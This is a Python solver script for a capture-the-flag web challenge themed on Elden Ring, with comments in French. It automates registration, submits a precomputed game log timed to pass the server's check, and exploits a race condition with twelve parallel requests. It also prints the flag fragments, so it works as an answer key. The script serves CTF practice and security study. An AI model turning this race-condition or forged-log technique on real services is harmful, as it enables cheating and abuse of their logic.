#!/usr/bin/env python3
"""Elden Lord: The Forge (id 113) — solveur complet.

Deroulement :
  1. Inscription + prologue (POST /api/prologue/complete).
  2. Caelid : /api/caelid/begin donne un seed ; caelid-sim.mjs est le code de
     simulation exact utilise par le serveur. On calcule une sequence d'entrees
     gagnante localement (caelid_solve.mjs), on attend la duree reelle du run
     (le serveur verifie que le temps ne s'ecoule pas trop vite), puis on poste
     /api/caelid/finish avec runId/log/hash => fragment I "dr4g0n_sl4y3r".
  3. Patches : POST /api/patches/line/7 avec les 3 reponses
     ["Guts", "Black Swordsman", "chosen"] => fragment II "b0rn_ch0s3n".
  4. Redeem des deux codes aux Twin Maiden Husks (avec le cooldown de ~5s),
     puis forge du Greatsword chez Hewg (/api/hewg/hone).
  5. Margit : /api/margit/provoke ouvre sa garde, puis on envoie des
     /api/margit/strike en parallele (race condition : la garde est testee puis
     les degats appliques sans transaction) => fragment III "f3ll_0m3n".
  6. Assemblage des trois fragments : shellmates{...} (joints par "_" dans
     l'ordre I, II, III).
"""
import json, os, re, secrets, subprocess, sys, threading, time
import requests, urllib3
urllib3.disable_warnings()

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = sys.argv[1] if len(sys.argv) > 1 else "https://web-elden-lord.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})

def req(method, path, **kw):
    last = None
    for i in range(20):
        try:
            return s.request(method, BASE + path, timeout=20, **kw)
        except Exception as e:
            last = e; time.sleep(0.25 * (i + 1))
    raise last

# 1. Compte + prologue
u = "tarn" + secrets.token_hex(3); pw = "Password123"; em = u + "@x.com"
r = req("POST", "/register", data={"username": u, "email": em, "password": pw})
print("[*] register:", r.status_code, r.text[:100])
r = req("POST", "/api/prologue/complete", json={})
print("[*] prologue:", r.status_code, r.text[:150])

# 2. Caelid
r = req("POST", "/api/caelid/begin", json={})
print("[*] caelid begin:", r.status_code, r.text[:200])
b = r.json(); seed = b["seed"]; run_id = b["runId"]
sol = json.loads(subprocess.check_output(["node", os.path.join(HERE, "caelid_solve.mjs"), str(seed)]).decode())
print(f"[*] run calcule: status={sol['status']} ticks={sol['ticks']} hash={sol['hash']}")
time.sleep(sol["ticks"] / 60.0 + 2.0)
r = req("POST", "/api/caelid/finish", json={"runId": run_id, "log": sol["log"], "hash": sol["hash"]})
print("[*] caelid finish:", r.status_code, r.text)
cj = r.json(); assert cj.get("ok"), cj
frag1 = cj["words"]

# 3. Oath de Patches via POST sur /api/patches/line/7
r = req("POST", "/api/patches/line/7", json={"answers": ["Guts", "Black Swordsman", "chosen"]})
print("[*] patches oath:", r.status_code, r.text)
oj = r.json(); assert oj.get("ok"), oj
frag2 = oj["words"]

# 4. Redeem des mots puis hone
for code, wait in ((frag1, 0), (frag2, 6)):
    if wait: time.sleep(wait)
    r = req("POST", "/api/roundtable/redeem", json={"code": code})
    print("[*] redeem", code, ":", r.status_code, r.text)
time.sleep(6)
r = req("POST", "/api/hewg/hone", json={})
print("[*] hone:", r.status_code, r.text[:200])

# 5. Margit : race condition strike en parallele apres provoke
r = req("POST", "/api/margit/provoke", json={})
print("[*] provoke:", r.status_code, r.text)
cookies = s.cookies.get_dict()
N = 12; barrier = threading.Barrier(N); results = []
def hit(i):
    ss = requests.Session(); ss.verify = False; ss.headers.update({"Connection": "close"})
    barrier.wait()
    try:
        rr = ss.post(BASE + "/api/margit/strike", json={}, cookies=cookies, timeout=15)
        results.append((i, rr.status_code, rr.text))
    except Exception as e:
        results.append((i, "ERR", repr(e)))
ts = [threading.Thread(target=hit, args=(i,)) for i in range(N)]
for t in ts: t.start()
for t in ts: t.join()
frag3 = None
for i, code, txt in sorted(results):
    print("[*] strike", i, code, txt[:160])
    try:
        j = json.loads(txt)
        if j.get("words"): frag3 = j["words"]
    except Exception:
        pass
assert frag3, "Margit n'est pas tombe"
print("[+] fragments:", frag1, frag2, frag3)
flag = "shellmates{" + "_".join([frag1, frag2, frag3]) + "}"
print("[+] FLAG (assemblage des 3 fragments):", flag)
open(os.path.join(HERE, "forge_flag.txt"), "w").write(flag + "\n")
